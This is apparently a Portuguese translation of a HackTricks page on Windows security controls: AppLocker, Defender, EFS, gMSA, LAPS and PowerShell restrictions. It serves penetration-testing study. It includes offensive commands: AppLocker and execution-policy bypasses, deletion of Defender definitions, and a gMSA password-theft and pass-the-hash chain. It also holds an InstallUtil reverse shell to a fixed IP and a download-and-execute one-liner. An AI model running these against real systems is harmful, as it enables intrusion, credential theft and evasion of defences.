# <span class="translation-source-anchor" id="windows-security-controls"></span>Controles de segurança do Windows

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Política do AppLocker

Uma lista de permissões de aplicativos é uma lista de aplicativos de software ou executáveis aprovados que podem estar presentes e ser executados em um sistema. O objetivo é proteger o ambiente contra malware nocivo e software não aprovado que não esteja alinhado às necessidades específicas da empresa.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) é a **solução da Microsoft para listas de permissões de aplicativos** e dá aos administradores de sistema controle sobre **quais aplicativos e arquivos os usuários podem executar**. Ele oferece **controle granular** sobre executáveis, scripts, arquivos do Windows Installer, DLLs, aplicativos empacotados e instaladores de aplicativos empacotados.\
É comum as organizações **bloquearem cmd.exe e PowerShell.exe** e o acesso de gravação a determinados diretórios, **mas tudo isso pode ser contornado**.

### <span class="translation-source-anchor" id="check"></span>Verificação

Verifique quais arquivos/extensões estão na lista de bloqueio/permitidos:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

Este caminho do Registro contém as configurações e políticas aplicadas pelo AppLocker, permitindo revisar o conjunto atual de regras aplicadas no sistema:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Contorno

- **Pastas graváveis** úteis para contornar a política do AppLocker: se o AppLocker permitir a execução de qualquer conteúdo dentro de `C:\Windows\System32` ou `C:\Windows`, há **pastas graváveis** que você pode usar para **contornar isso**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Binários [**"LOLBAS"**](https://lolbas-project.github.io/) geralmente **confiáveis** também podem ser úteis para contornar o AppLocker.
- **Regras mal escritas também podem ser contornadas**
  - Por exemplo, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, você pode criar uma **pasta chamada `allowed`** em qualquer lugar, e ela será permitida.
  - As organizações também costumam se concentrar em **bloquear o executável `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, mas se esquecem dos **outros** [**locais do executável do PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), como `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` ou `PowerShell_ISE.exe`.
- **A aplicação de regras a DLLs raramente é habilitada** devido à carga adicional que pode impor ao sistema e à quantidade de testes necessários para garantir que nada seja prejudicado. Portanto, usar **DLLs como backdoors ajudará a contornar o AppLocker**.
- Você pode usar [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ou [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) para **executar código PowerShell** em qualquer processo e contornar o AppLocker. Para mais informações, consulte: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Armazenamento de credenciais

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Gerenciador de Contas de Segurança (SAM)

As credenciais locais estão neste arquivo; as senhas são armazenadas como hashes.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Autoridade de Segurança Local (LSA) - LSASS

As **credenciais** (com hash) são **salvas** na **memória** deste subsistema por motivos de logon único (SSO).\
A **LSA** administra a **política de segurança** local (política de senhas, permissões de usuários...), a **autenticação**, os **tokens de acesso**...\
A LSA será responsável por **verificar** as credenciais fornecidas no arquivo **SAM** (para um logon local) e **se comunicar** com o **controlador de domínio** para autenticar um usuário do domínio.

As **credenciais** são **salvas** no **processo LSASS**: tíquetes Kerberos, hashes NT e LM e senhas facilmente descriptografadas.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Segredos da LSA

A LSA pode salvar algumas credenciais no disco:

- Senha da conta de computador do Active Directory (controlador de domínio inacessível).
- Senhas das contas dos serviços do Windows
- Senhas de tarefas agendadas
- Outras (senha de aplicações IIS...)

### NTDS.dit

É o banco de dados do Active Directory. Ele está presente apenas nos controladores de domínio.

## Defender

O [**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) é um antivírus disponível no Windows 10 e no Windows 11, bem como em versões do Windows Server. Ele **bloqueia** ferramentas comuns de pentest, como o **`WinPEAS`**. No entanto, há maneiras de **contornar essas proteções**.

### <span class="translation-source-anchor" id="check-1"></span>Verificação

Para verificar o **status** do **Defender** , você pode executar o cmdlet do PowerShell **`Get-MpComputerStatus`** (verifique o valor de **`RealTimeProtectionEnabled`** para saber se está ativo):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Para enumerá-lo, você também pode executar:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Sistema de Arquivos Criptografados (EFS)

O EFS protege arquivos por meio de criptografia, usando uma **chave simétrica** conhecida como **Chave de Criptografia de Arquivo (FEK)**. Essa chave é criptografada com a **chave pública** do usuário e armazenada no **fluxo de dados alternativo** $EFS do arquivo criptografado. Quando é necessário descriptografar, a **chave privada** correspondente do certificado digital do usuário é usada para descriptografar a FEK do fluxo $EFS. Mais detalhes podem ser encontrados [aqui](https://en.wikipedia.org/wiki/Encrypting_File_System).

Os **cenários de descriptografia sem intervenção do usuário** incluem:

- Quando arquivos ou pastas são movidos para um sistema de arquivos que não usa EFS, como [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), eles são descriptografados automaticamente.
- Arquivos criptografados enviados pela rede usando o protocolo SMB/CIFS são descriptografados antes da transmissão.

Esse método de criptografia permite **acesso transparente** aos arquivos criptografados pelo proprietário. No entanto, simplesmente alterar a senha do proprietário e fazer login não permitirá a descriptografia.

**Principais conclusões**:

- O EFS usa uma FEK simétrica, criptografada com a chave pública do usuário.
- A descriptografia usa a chave privada do usuário para acessar a FEK.
- A descriptografia automática ocorre em condições específicas, como ao copiar para FAT32 ou durante a transmissão pela rede.
- O proprietário pode acessar os arquivos criptografados sem etapas adicionais.

### <span class="translation-source-anchor" id="check-efs-info"></span>Verificar informações do EFS

Verifique se um **usuário** já **usou** este **serviço** , verificando se este caminho existe:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

Verifique **quem** tem **acesso** ao arquivo usando cipher /c \<file>\
Você também pode usar `cipher /e` e `cipher /d` dentro de uma pasta para **criptografar** e **descriptografar** todos os arquivos

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Descriptografar arquivos EFS

#### <span class="translation-source-anchor" id="being-authority-system"></span>Tornando-se Autoridade do Sistema

Este método exige que o **usuário vítima** esteja **executando** um **processo** no host. Se esse for o caso, usando uma sessão `meterpreter`, você pode se passar pelo token do processo do usuário (`impersonate_token` de `incognito`). Ou você pode simplesmente `migrate` para o processo do usuário.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Sabendo a senha do usuário

A documentação do Mimikatz explica como importar o material do certificado/chave privada do usuário e descriptografar arquivos protegidos por EFS quando a senha é conhecida.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Contas de serviço gerenciadas de grupo (gMSA)

A Microsoft desenvolveu as **Contas de serviço gerenciadas de grupo (gMSA)** para simplificar o gerenciamento de contas de serviço em infraestruturas de TI. Diferentemente das contas de serviço tradicionais, que frequentemente têm a configuração "**A senha nunca expira**" ativada, as gMSAs oferecem uma solução mais segura e fácil de gerenciar:

- **Gerenciamento automático de senhas**: as gMSAs usam uma senha complexa de 240 caracteres, que muda automaticamente de acordo com a política do domínio ou do computador. Esse processo é gerenciado pelo Serviço de Distribuição de Chaves (KDC) da Microsoft, eliminando a necessidade de atualizações manuais de senha.
- **Segurança aprimorada**: essas contas não podem ser bloqueadas e não podem ser usadas para logins interativos, o que aumenta sua segurança.
- **Suporte a vários hosts**: as gMSAs podem ser compartilhadas entre vários hosts, tornando-as ideais para serviços executados em vários servidores.
- **Capacidade de tarefas agendadas**: ao contrário das contas de serviço gerenciadas, as gMSAs permitem executar tarefas agendadas.
- **Gerenciamento simplificado de SPNs**: o sistema atualiza automaticamente o Service Principal Name (SPN) quando há alterações nos detalhes sAMaccount do computador ou no nome DNS, simplificando o gerenciamento de SPNs.

As senhas das gMSAs são armazenadas na propriedade LDAP _**msDS-ManagedPassword**_ e são redefinidas automaticamente a cada 30 dias pelos Controladores de Domínio (DCs). Essa senha, um blob de dados criptografado conhecido como [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e), só pode ser recuperada por administradores autorizados e pelos servidores nos quais as gMSAs estão instaladas, garantindo um ambiente seguro. Para acessar essas informações, é necessária uma conexão segura, como LDAPS, ou a conexão deve ser autenticada com 'Sealing & Secure'.

![Repassando a autenticação NTLM para recuperar uma senha de gMSA](../../images/asd1.png)<sup>[[1]](#references)</sup>

Você pode ler essa senha com [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**<sup>[[2]](#references)</sup>

```
/GMSAPasswordReader --AccountName jkohler
```

[**Encontre mais informações na pesquisa original arquivada**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/).<sup>[[1]](#references)</sup>

A mesma pesquisa explica como um **ataque de retransmissão NTLM** pode obter uma **senha de gMSA** quando o principal retransmitido tem autorização para ler `msDS-ManagedPassword`.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>Abuso de encadeamento de ACLs para ler a senha gerenciada de gMSA (GenericAll -> ReadGMSAPassword)

Em muitos ambientes, usuários com poucos privilégios podem chegar aos segredos de gMSA sem comprometer os DCs, abusando de ACLs de objetos configuradas incorretamente:<sup>[[3]](#references)</sup>

- A um grupo que você pode controlar (por exemplo, por meio de GenericAll/GenericWrite) é concedido `ReadGMSAPassword` sobre uma gMSA.
- Ao se adicionar a esse grupo, você herda o direito de ler o blob `msDS-ManagedPassword` da gMSA via LDAP e derivar credenciais NTLM utilizáveis.

Fluxo de trabalho típico:

1) Descubra o caminho com o BloodHound e marque como Owned os principais que você controla. Procure por relações como:
   - GrupoA Controle total -> GrupoB; GrupoB Ler senha de gMSA -> gMSA

2) Adicione-se ao grupo intermediário que você controla (exemplo com bloodyAD):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) Leia a senha gerenciada da gMSA via LDAP e derive o hash NTLM. O NetExec automatiza a extração de `msDS-ManagedPassword` e a conversão para NTLM:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) Autentique-se como a gMSA usando o hash NTLM (sem precisar da senha em texto simples). Se a conta estiver no grupo Remote Management Users, o WinRM funcionará diretamente:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- As leituras LDAP de `msDS-ManagedPassword` exigem sealing (por exemplo, LDAPS/sign+seal). As ferramentas fazem isso automaticamente.
- As gMSAs geralmente recebem direitos locais, como WinRM; valide a associação a grupos (por exemplo, Remote Management Users) para planejar o movimento lateral.
- Se você só precisa do blob para calcular o NTLM por conta própria, consulte a estrutura MSDS-MANAGEDPASSWORD_BLOB.

Outro caminho de ACL é uma concessão de gravação no próprio objeto gMSA. `msDS-GroupMSAMembership` é o descritor de segurança usado para determinar quais principais podem recuperar a senha gerenciada. O GUID do esquema é `888eedd6-ce04-df40-b462-b8a50e41ba38`. Uma ACE `WriteProperty` exata nesse atributo para um grupo que você controla pode ser uma opção para alterar a lista de leitores; isso é diferente de já estar listado como leitor. Confirme a DACL completa, as ACEs de negação e herdadas, bem como as permissões efetivas, antes de considerar o caminho utilizável. Uma nova associação a um grupo também exige a atualização do token/da sessão antes de tentar ler uma senha.<sup>[[7]](#references)</sup>



## LAPS

A **Local Administrator Password Solution (LAPS)**, disponível para download na [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899), permite gerenciar as senhas de Administrador locais. Essas senhas, que são **aleatórias**, exclusivas e **alteradas regularmente**, são armazenadas centralmente no Active Directory. O acesso a essas senhas é restrito por meio de ACLs a usuários autorizados. Com as permissões necessárias concedidas, é possível ler as senhas de administrador local.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Modo de Linguagem Restrita do PS

O [**Modo de Linguagem Restrita**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) do PowerShell **bloqueia muitos dos recursos** necessários para usar o PowerShell de forma eficaz, como bloquear objetos COM, permitir apenas tipos .NET aprovados, fluxos de trabalho baseados em XAML, classes do PowerShell e muito mais.

### <span class="translation-source-anchor" id="check-2"></span>**Verificar**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Contornar

```bash
#Easy bypass
Powershell -version 2
```

Nas versões atuais do Windows, esse método de contorno não funciona mais, mas você pode usar [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Para compilá-lo, talvez seja necessário**  **** _**Adicionar uma Referência**_ -> _Navegar_ ->_Navegar_ -> adicionar `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` e **alterar o projeto para .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Contorno direto:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell reverso:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Você pode usar [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ou [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) para **executar código do Powershell** em qualquer processo e contornar o modo restrito. Para mais informações, consulte: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Política de Execução do PS

Por padrão, ela é definida como **restrita.** Principais maneiras de contornar essa política:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Você encontra mais informações [aqui](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interface do Provedor de Suporte de Segurança (SSPI)

É a API que pode ser usada para autenticar usuários.

O SSPI seleciona um protocolo de autenticação adequado para duas máquinas que se comunicam, dando preferência ao Kerberos quando disponível. Esses protocolos são implementados por provedores de suporte de segurança (SSPs), instalados como DLLs no Windows; ambos os pares devem oferecer suporte ao provedor negociado.

### <span class="translation-source-anchor" id="main-ssps"></span>Principais SSPs

- **Kerberos**: o preferido
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** e **NTLMv2**: por motivos de compatibilidade
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: servidores Web e LDAP; senha na forma de um hash MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL e TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: usado para negociar o protocolo a ser utilizado (Kerberos ou NTLM, sendo Kerberos o padrão)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>A negociação pode oferecer vários métodos ou apenas um.

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Controle de Conta de Usuário

O [Controle de Conta de Usuário (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) é um recurso que permite **solicitar consentimento para atividades com privilégios elevados**.


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Retransmissão para gMSA – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [Leitor de senhas GMSA](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: gMSA via encadeamento de direitos para WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – Contornando o AppLocker e o modo de linguagem restrita do PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 15 maneiras de contornar a política de execução do PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [como fazer ~ descriptografar arquivos EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Atributo ms-DS-GroupMSAMembership da Microsoft](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
